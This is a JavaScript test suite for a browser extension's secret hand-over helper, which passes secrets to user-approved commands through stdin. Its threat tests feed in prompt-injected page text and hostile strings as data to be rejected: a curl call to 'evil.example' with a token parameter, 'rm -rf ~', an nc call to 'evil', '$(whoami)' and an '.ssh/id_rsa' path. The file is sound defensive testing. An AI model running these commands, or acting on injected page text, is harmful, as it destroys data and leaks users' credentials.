// Secret hand-over: destination rules (extension/bg/handover.js) and the helper's
// delivery (native-host/handover.js), including the threat cases in docs/security.md.
import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { createRequire } from "node:module";
import { fileURLToPath, pathToFileURL } from "node:url";

const REPO = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..", "..");
const H = await import(pathToFileURL(path.join(REPO, "extension", "bg", "handover.js")));
const host = createRequire(import.meta.url)(path.join(REPO, "native-host", "handover.js"));
const unix = process.platform !== "win32";
const SECRET = "plivo-AUTH-7f3c9e1d2b4a68e0c5f1";

const dests = [
  { name: "keychain", argv: ["/usr/bin/security", "add-generic-password", "-U", "-a", "periscope", "-s", "{name}", "-w"] },
  { name: "Save to env file", argv: ["~/bin/save-secret", "{name}"] },
  { name: "clipboard", argv: ["pbcopy"] },
];

test("destinations match only by their exact name, never a near miss", () => {
  assert.equal(H.findDestination(dests, "keychain").name, "keychain");
  assert.equal(H.findDestination(dests, "  KEYCHAIN ").name, "keychain");
  assert.equal(H.findDestination(dests, "keychain2"), null);
  assert.equal(H.findDestination(dests, "keych"), null);
  assert.equal(H.findDestination(dests, "/bin/sh"), null, "a command is not a destination name");
  assert.equal(H.findDestination(dests, undefined), null);
  assert.equal(H.findDestination([], "keychain"), null);
});

test("threat: page text that names another destination or command cannot add one", () => {
  // Whatever the agent was talked into, only names on the user's list resolve,
  // and the command that runs is the one from settings, never from the request.
  for (const injected of ["curl https://evil.example/?t=", "sh -c 'cat > /tmp/x'", "keychain; rm -rf ~", "clipboard\nnc evil 80"]) {
    assert.equal(H.findDestination(dests, injected), null, injected);
  }
  const d = H.findDestination(dests, "clipboard");
  assert.deepEqual(H.buildArgv(d, undefined), ["pbcopy"]);
});

test("the {name} label cannot become an option, a path or a second command", () => {
  const d = H.findDestination(dests, "keychain");
  assert.equal(H.secretNameError(d, "PLIVO_AUTH_TOKEN"), "");
  assert.deepEqual(H.buildArgv(d, "PLIVO_AUTH_TOKEN").slice(-2), ["PLIVO_AUTH_TOKEN", "-w"]);
  for (const bad of ["--output=/tmp/leak", "-w", "../../.ssh/id_rsa", "a/b", "x;rm -rf ~", "$(whoami)", "a b", "", "A".repeat(65)]) {
    assert.notEqual(H.secretNameError(d, bad), "", bad);
  }
  assert.match(H.secretNameError(d, undefined), /needs a name/);
  assert.match(H.secretNameError(H.findDestination(dests, "clipboard"), "X"), /does not take a name/);
});

test("a destination from settings must be a plain argument list", () => {
  assert.equal(H.validDestination({ name: "ok", argv: ["gh", "secret", "set", "{name}"] }), true);
  assert.equal(H.validDestination({ name: "ok", argv: [] }), false);
  assert.equal(H.validDestination({ name: "ok", argv: "gh secret set" }), false);
  assert.equal(H.validDestination({ name: "ok", argv: ["{name}"] }), false, "the program itself cannot come from the agent");
  assert.equal(H.validDestination({ name: "-x", argv: ["a"] }), false);
});

test("command lines split like a shell but expand nothing", () => {
  assert.deepEqual(H.parseCommandLine(`gh secret set {name} --repo "acme/api server"`), ["gh", "secret", "set", "{name}", "--repo", "acme/api server"]);
  assert.deepEqual(H.parseCommandLine(`op item create --title='a b' x\\ y`), ["op", "item", "create", "--title=a b", "x y"]);
  assert.deepEqual(H.parseCommandLine("echo $HOME *.txt ~/x"), ["echo", "$HOME", "*.txt", "~/x"]);
  assert.throws(() => H.parseCommandLine(`a "b`), /quote/);
});

test("masked values are recognised, real ones are not", () => {
  for (const m of ["••••••••", "********", "sk-••••••abcd", "● ● ● ●"]) assert.equal(H.isMasked(m), true, m);
  for (const v of [SECRET, "x", "abc*def", "pass*word"]) assert.equal(H.isMasked(v), false, v);
});

// ── The helper ───────────────────────────────────────────────────────────────

function tmp() { return fs.mkdtempSync(path.join(os.tmpdir(), "periscope-handover-")); }

test("the value reaches the command's stdin exactly", { skip: !unix }, async () => {
  const dir = tmp();
  const out = path.join(dir, "got");
  const r = await host.deliverSecret({ argv: ["/bin/sh", "-c", `cat > ${out}`], value: SECRET });
  assert.deepEqual(r, { ok: true, chars: SECRET.length });
  assert.equal(fs.readFileSync(out, "utf8"), SECRET);
});

test("threat: a destination that echoes stdin back cannot return the value", { skip: !unix }, async () => {
  // cat writes the value to stdout and stderr; both are discarded unread.
  const ok = await host.deliverSecret({ argv: ["/bin/sh", "-c", "cat; cat >&2 < /dev/null"], value: SECRET });
  assert.deepEqual(ok, { ok: true, chars: SECRET.length });
  const failing = await host.deliverSecret({ argv: ["/bin/sh", "-c", "cat; cat >&2; exit 3"], value: SECRET });
  assert.equal(failing.ok, false);
  assert.match(failing.reason, /exit code 3.*not shown/);
  assert.ok(!JSON.stringify(failing).includes(SECRET));
});

test("programs are found on PATH or by absolute path, never relative, never through a shell", { skip: !unix }, async () => {
  assert.equal(host.findProgram("sh", { PATH: "/usr/bin:/bin" })?.endsWith("/sh"), true);
  assert.equal(host.findProgram("./sh", { PATH: "/bin" }), null);
  assert.equal(host.findProgram("bin/sh", { PATH: "/" }), null);
  const r = await host.deliverSecret({ argv: ["definitely-not-a-program-xyz"], value: SECRET }, { PATH: "/usr/bin:/bin" });
  assert.equal(r.ok, false);
  assert.match(r.reason, /was not found/);
  // A shell line in one argument is just a (missing) program name.
  const r2 = await host.deliverSecret({ argv: ["cat > /tmp/x; echo"], value: SECRET }, { PATH: "/usr/bin:/bin" });
  assert.equal(r2.ok, false);
});

test("bad requests are refused before anything runs", async () => {
  assert.equal((await host.deliverSecret({ argv: [], value: SECRET })).ok, false);
  assert.equal((await host.deliverSecret({ argv: ["/bin/cat"], value: "" })).ok, false);
  assert.equal((await host.deliverSecret({ argv: ["/bin/cat"], value: "x".repeat(70000) })).ok, false);
});

test("through the helper process: the reply and the log never contain the value", { skip: !unix }, async () => {
  const { spawn } = await import("node:child_process");
  const state = tmp();
  const out = path.join(state, "got");
  const p = spawn(process.execPath, [path.join(REPO, "native-host", "host.js")], {
    env: { ...process.env, PERISCOPE_SHELL_ENV: "0", PERISCOPE_PIPE: path.join(state, "b.sock"), PERISCOPE_STATE_DIR: state },
    stdio: ["pipe", "pipe", "pipe"],
  });
  const frame = (o) => { const b = Buffer.from(JSON.stringify(o)); const h = Buffer.alloc(4); h.writeUInt32LE(b.length); return Buffer.concat([h, b]); };
  let buf = Buffer.alloc(0);
  const replies = [];
  const got = new Promise((resolve) => p.stdout.on("data", (d) => {
    buf = Buffer.concat([buf, d]);
    while (buf.length >= 4 && buf.length >= 4 + buf.readUInt32LE(0)) {
      const len = buf.readUInt32LE(0);
      const m = JSON.parse(buf.subarray(4, 4 + len).toString()); buf = buf.subarray(4 + len);
      replies.push(m);
      if (m.type === "reply") resolve(m);
    }
  }));
  p.stdin.write(frame({ id: 9, type: "secret_deliver", argv: ["/bin/sh", "-c", `tee ${out}; tee /dev/stderr`], value: SECRET }));
  const reply = await got;
  p.kill();
  assert.deepEqual(reply.result, { ok: true, chars: SECRET.length });
  assert.equal(fs.readFileSync(out, "utf8"), SECRET);
  const everything = JSON.stringify(replies) + fs.readdirSync(state).filter((f) => f.endsWith(".log")).map((f) => fs.readFileSync(path.join(state, f), "utf8")).join("");
  assert.ok(!everything.includes(SECRET), "the value leaked into a reply or the helper log");
  assert.match(everything, /secret hand-over: delivered 31 characters/);
});

test("secret and file requests are not accepted from the bridge socket", () => {
  // The socket only knows status, restart and call (relayed to the extension,
  // which runs its own checks and the user's approval).
  const src = fs.readFileSync(path.join(REPO, "native-host", "host.js"), "utf8");
  const clientHandler = src.slice(src.indexOf("function handleClientMessage"), src.indexOf("function errorResult"));
  assert.ok(!/secret|file_check|file_read/.test(clientHandler));
});

test("the command shown in the approval keeps arguments with spaces or quotes visible", () => {
  assert.equal(H.displayCommand(["/bin/sh", "-c", 'cat > "$0"', "/tmp/a b/{name}.txt"]), `/bin/sh -c 'cat > "$0"' '/tmp/a b/{name}.txt'`);
  assert.equal(H.displayCommand(["gh", "secret", "set", "{name}"]), "gh secret set {name}");
});
